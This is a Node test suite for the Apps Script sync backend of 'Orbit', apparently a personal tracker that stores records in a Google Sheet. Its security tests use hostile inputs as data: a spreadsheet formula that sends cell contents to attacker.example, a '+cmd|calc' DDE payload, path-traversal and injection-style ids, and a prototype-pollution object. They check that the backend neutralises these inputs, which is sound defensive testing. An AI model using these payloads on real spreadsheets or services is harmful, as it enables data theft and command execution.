// Runs the real Apps Script sources against in-memory fakes:  npm test  (in v1/backend)
import assert from 'node:assert/strict'
import { readFileSync } from 'node:fs'
import { beforeEach, describe, test } from 'node:test'
import { loadBackend, post } from '../tools/fakes.mjs'

let w // fake world
let key
const rows = (name) => w.cells(name).slice(1).filter((l) => l && l.some((v) => v !== '' && v !== undefined))
const header = (name) => w.cells(name)[0]
const col = (name, h) => rows(name).map((r) => r[header(name).indexOf(h)])

const area = (id, name, t = 1000) => ({ id, name, color: 'blue', icon: 'x', order: 0, updatedAt: t, deleted: 0, dirty: 1 })
const tracker = (id, name, areaId, t = 1000, extra = {}) => ({
  id, name, areaId, kind: 'duration', icon: 'x', polarity: 'good', showOnToday: true, archived: false, order: 0, createdAt: 1,
  updatedAt: t, deleted: 0, dirty: 1, ...extra,
})
const entry = (id, trackerId, date, value, t = 1000) => ({ id, trackerId, date, value, source: 'app', createdAt: t, updatedAt: t, deleted: 0, dirty: 1 })

const sync = (body) => post(w.ctx, { key, op: 'sync', ...body })

beforeEach(() => {
  w = loadBackend()
  w.ctx.setup()
  key = w.props.get('ORBIT_KEY')
})

describe('setup', () => {
  test('creates Orbit/Orbit DB with the tabs, a 64-char key and the weekly backup trigger', () => {
    assert.equal(key.length, 64)
    assert.deepEqual(w.tabs().map((t) => t.title), ['Areas', 'Trackers', 'Entries', 'Health', 'Settings'])
    assert.deepEqual(header('Entries').slice(-5), ['id', 'updatedAt', 'deleted', 'rev', 'data'])
    const db = w.files.get(w.props.get('ORBIT_SHEET_ID'))
    assert.equal(w.files.get(db.parents[0]).name, 'Orbit')
    assert.equal(w.triggers.length, 1)
    assert.match(w.logs.join('\n'), /Your key/)
  })

  test('running it again keeps the key, the sheet and the trigger', () => {
    const id = w.props.get('ORBIT_SHEET_ID')
    w.ctx.setup()
    assert.equal(w.props.get('ORBIT_KEY'), key)
    assert.equal(w.props.get('ORBIT_SHEET_ID'), id)
    assert.equal(w.triggers.length, 1)
  })
})

describe('security', () => {
  test('the manifest asks only for per-file Drive access and triggers', () => {
    const m = JSON.parse(readFileSync(new URL('../src/appsscript.json', import.meta.url)))
    assert.deepEqual(m.oauthScopes, ['https://www.googleapis.com/auth/drive.file', 'https://www.googleapis.com/auth/script.scriptapp'])
    assert.equal(m.webapp.executeAs, 'USER_DEPLOYING')
  })

  test('the sources use no service that needs broad access', () => {
    for (const f of ['Main.js', 'Store.js', 'Setup.js', 'Tables.js']) {
      const src = readFileSync(new URL(`../src/${f}`, import.meta.url), 'utf8')
        .replace(/\/\*[\s\S]*?\*\//g, '')
        .replace(/^\s*\/\/.*$/gm, '')
      assert.doesNotMatch(src,/\b(SpreadsheetApp|DriveApp|GmailApp|UrlFetchApp|eval)\b/, f)
    }
  })

  test('rejects a missing or wrong key with the same answer', () => {
    assert.equal(post(w.ctx, { op: 'ping' }).error, 'unauthorized')
    assert.equal(post(w.ctx, { key: key.slice(0, -1) + 'x', op: 'ping' }).error, 'unauthorized')
    assert.equal(post(w.ctx, { key: 12345, op: 'ping' }).error, 'unauthorized')
    assert.equal(JSON.parse(w.ctx.doPost({ postData: { contents: 'null' } }).getContent()).error, 'unauthorized')
    assert.equal(JSON.parse(w.ctx.doPost({ postData: { contents: '{not json' } }).getContent()).error, 'bad-request')
    assert.equal(post(w.ctx, { key, op: 'ping' }).ok, true)
  })

  test('doGet exposes no data', () => {
    const r = JSON.parse(w.ctx.doGet().getContent())
    assert.deepEqual(Object.keys(r).sort(), ['app', 'ok', 'ready', 'version'])
  })

  test('rotateKey invalidates the old key', () => {
    w.ctx.rotateKey()
    assert.equal(post(w.ctx, { key, op: 'ping' }).error, 'unauthorized')
  })

  test('formula-looking text is written raw, never as a formula', () => {
    const evil = '=IMPORTXML("https://attacker.example/?d="&A2,"//x")'
    sync({ push: { trackers: [tracker('t1', evil, 'a1')], entries: [{ ...entry('e1', 't1', '2026-12-01', 1), note: '+cmd|calc' }] } })
    assert.ok(w.calls.valueWrites.length > 0)
    assert.ok(w.calls.valueWrites.every((o) => o === 'RAW'))
    assert.deepEqual(col('Trackers', 'Name'), [evil])
    assert.deepEqual(col('Entries', 'Note'), ['+cmd|calc'])
  })

  test('rejects malformed ids, dates, timestamps and oversized records', () => {
    const r = sync({
      push: {
        entries: [
          entry('../etc', 't1', '2026-12-01', 1),
          entry('=A1', 't1', '2026-12-01', 1),
          { ...entry('ok-1', 't1', '2026-12-01', 1), updatedAt: 'soon' },
          { ...entry('big', 't1', '2026-12-01', 1), note: 'x'.repeat(50000) },
          entry('ok-2', 't1', '2026-12-01', 1),
        ],
        health: [{ date: '2026-12-01; DROP', sleepMin: 1, updatedAt: 1 }],
      },
    })
    assert.equal(r.accepted, 1)
    assert.deepEqual(col('Entries', 'id'), ['ok-2'])
    assert.equal(rows('Health').length, 0)
  })

  test('odd field values cannot break the sheet write', () => {
    const r = sync({
      push: {
        trackers: [tracker('t1', 'Odd', 'a1', 1000, { unit: { x: 1 }, kind: 'number', goal: { target: [1], per: {} } })],
        entries: [{ ...entry('e1', 't1', '2026-12-01', 1), value: { $gt: 1 }, note: ['a'], start: 'yesterday' }],
        health: [{ date: '2026-12-01', sleepMin: 'lots', updatedAt: 1 }],
        areas: [{ ...area('a1', 'Proto'), ['__proto__']: { polluted: 1 } }],
      },
    })
    assert.equal(r.accepted, 4)
    assert.deepEqual(col('Entries', 'Value'), [''])
    assert.equal(({}).polluted, undefined)
    assert.equal(sync({ since: 0 }).changes.entries[0].value.$gt, 1, 'the record itself is kept as sent')
  })

  test('internal errors do not leak details', () => {
    w.files.get(w.props.get('ORBIT_SHEET_ID')).trashed = true
    const r = post(w.ctx, { key, op: 'ping' })
    assert.equal(r.error, 'server-error')
    assert.match(w.logs.join('\n'), /ERROR/)
  })
})

describe('sync', () => {
  test('stores pushed records with readable columns and strips the dirty flag', () => {
    const r = sync({
      since: 0,
      push: {
        areas: [area('a1', 'Study')],
        trackers: [tracker('t1', 'Reading', 'a1')],
        entries: [entry('e1', 't1', '2026-12-01', 30), { ...entry('e2', 't1', '2026-12-02', 45), start: Date.parse('2026-12-02T08:00:00Z') }],
      },
    })
    assert.equal(r.ok, true)
    assert.equal(r.accepted, 4)
    assert.deepEqual(r.changes, {}, 'own writes are not echoed back')
    assert.equal(r.rev, 4)
    assert.deepEqual(col('Entries', 'Tracker'), ['Reading', 'Reading'])
    assert.deepEqual(col('Entries', 'Area'), ['Study', 'Study'])
    assert.deepEqual(col('Entries', 'Unit'), ['min', 'min'])
    assert.deepEqual(col('Entries', 'Start'), ['', '2026-12-02 08:00'])
    assert.deepEqual(col('Trackers', 'Area'), ['Study'])
    assert.equal('dirty' in JSON.parse(col('Entries', 'data')[0]), false)
    const ping = post(w.ctx, { key, op: 'ping' })
    assert.deepEqual(ping.counts, { areas: 1, trackers: 1, entries: 2, health: 0, settings: 0 })
    assert.match(ping.sheetUrl, /^https:\/\/docs\.google\.com\/spreadsheets\//)
  })

  test('one sync makes a single value write, however many rows change', () => {
    const base = Array.from({ length: 60 }, (_, i) => entry(`e${i}`, 't1', '2026-12-01', i, 1000))
    sync({ push: { entries: base } })
    const before = w.calls.valueWrites.length
    sync({ push: { entries: base.map((e) => ({ ...e, value: e.value + 100, updatedAt: 2000 })) } })
    assert.equal(w.calls.valueWrites.length - before, 1)
    assert.deepEqual(col('Entries', 'Value'), base.map((e) => e.value + 100))
  })

  test('the grid grows when a tab passes 1000 rows', () => {
    const batch = (from) => Array.from({ length: 1000 }, (_, i) => entry(`e${from + i}`, 't1', '2026-12-01', 1))
    sync({ push: { entries: batch(0) } })
    sync({ push: { entries: batch(1000) } })
    assert.equal(rows('Entries').length, 2000)
    assert.ok(w.calls.structural.includes('appendDimension'))
  })

  test('a second device pulls everything, then only what is new', () => {
    sync({ push: { areas: [area('a1', 'Study')], entries: [entry('e1', 't1', '2026-12-01', 30)] } })
    const first = sync({ since: 0 })
    assert.deepEqual(first.changes.areas.map((a) => a.id), ['a1'])
    assert.deepEqual(first.changes.entries.map((e) => e.id), ['e1'])
    assert.equal(first.more, false)
    assert.deepEqual(sync({ since: first.rev }).changes, {})
    sync({ since: first.rev, push: { entries: [entry('e2', 't1', '2026-12-02', 10, 2000)] } })
    assert.deepEqual(sync({ since: first.rev }).changes.entries.map((e) => e.id), ['e2'])
  })

  test('last write wins per record; the losing device gets the stored copy back', () => {
    sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 30, 5000)] } })
    const stale = sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 99, 4000)] } })
    assert.equal(stale.accepted, 0)
    assert.equal(stale.rejected.entries[0].value, 30)
    assert.equal(sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 77, 5000)] } }).accepted, 0, 'equal timestamps keep the stored copy')
    assert.equal(sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 60, 6000)] } }).accepted, 1)
    assert.deepEqual(col('Entries', 'Value'), [60])
    assert.equal(rows('Entries').length, 1, 'updated in place, not appended')
  })

  test('deletes travel as tombstones', () => {
    sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 30, 1000)] } })
    const before = sync({ since: 0 }).rev
    sync({ push: { entries: [{ ...entry('e1', 't1', '2026-12-01', 30, 2000), deleted: 1 }] } })
    assert.equal(sync({ since: before }).changes.entries[0].deleted, 1)
    assert.deepEqual(col('Entries', 'deleted'), [1])
  })

  test('large histories come in pages, including bulk-read pages', () => {
    sync({ push: { entries: Array.from({ length: 65 }, (_, i) => entry(`e${i}`, 't1', '2026-12-01', i)) } })
    const seen = []
    let since = 0
    let pages = 0
    for (;;) {
      const r = sync({ since, limit: 30 })
      seen.push(...(r.changes.entries ?? []).map((e) => e.id))
      since = r.rev
      pages++
      if (!r.more) break
    }
    assert.equal(pages, 3)
    assert.equal(new Set(seen).size, 65)
  })

  test('the same id twice in one push keeps the later copy', () => {
    sync({ push: { entries: [entry('e1', 't1', '2026-12-01', 1, 1000), entry('e1', 't1', '2026-12-01', 2, 2000)] } })
    assert.deepEqual(col('Entries', 'Value'), [2])
  })

  test('renaming a tracker or an area refreshes the readable names', () => {
    sync({ push: { areas: [area('a1', 'Study')], trackers: [tracker('t1', 'Reading', 'a1')], entries: [entry('e1', 't1', '2026-12-01', 30)] } })
    sync({ push: { trackers: [tracker('t1', 'Books', 'a1', 2000)] } })
    assert.deepEqual(col('Entries', 'Tracker'), ['Books'])
    sync({ push: { areas: [area('a1', 'Learning', 3000)] } })
    assert.deepEqual(col('Entries', 'Area'), ['Learning'])
    assert.deepEqual(col('Trackers', 'Area'), ['Learning'])
  })

  test('health rows are keyed by date', () => {
    const day = { date: '2026-12-02', sleepMin: 450, deepMin: 80, source: 'google-health', updatedAt: 1000, deleted: 0 }
    sync({ push: { health: [day] } })
    sync({ push: { health: [{ ...day, sleepMin: 480, updatedAt: 2000 }] } })
    assert.equal(rows('Health').length, 1)
    assert.deepEqual(col('Health', 'Sleep (h)'), [8])
  })

  test('ignores junk payloads and unknown ops', () => {
    assert.equal(sync({ push: { entries: [{ value: 1, updatedAt: 1 }, null, 7, [1]] } }).accepted, 0)
    assert.equal(sync({ push: 'nope' }).ok, true)
    assert.equal(sync({ push: { entries: 'nope' } }).ok, true)
    assert.equal(post(w.ctx, { key, op: 'drop-tables' }).error, 'unknown-op')
  })
})

describe('backup', () => {
  test('writes every record into Orbit/Backups and keeps the newest 8 files', () => {
    sync({ push: { areas: [area('a1', 'Study')], entries: [entry('e1', 't1', '2026-12-01', 30)] } })
    for (let i = 0; i < 10; i++) w.ctx.weeklyBackup()
    const backups = [...w.files.values()].find((f) => f.name === 'Backups')
    assert.equal(w.files.get(backups.parents[0]).name, 'Orbit')
    const kept = [...w.files.values()].filter((f) => f.parents.includes(backups.id) && !f.trashed)
    assert.equal(kept.length, 8)
    const data = JSON.parse(kept.at(-1).content)
    assert.equal(data.tables.entries[0].id, 'e1')
    assert.equal(data.tables.areas[0].name, 'Study')
  })
})
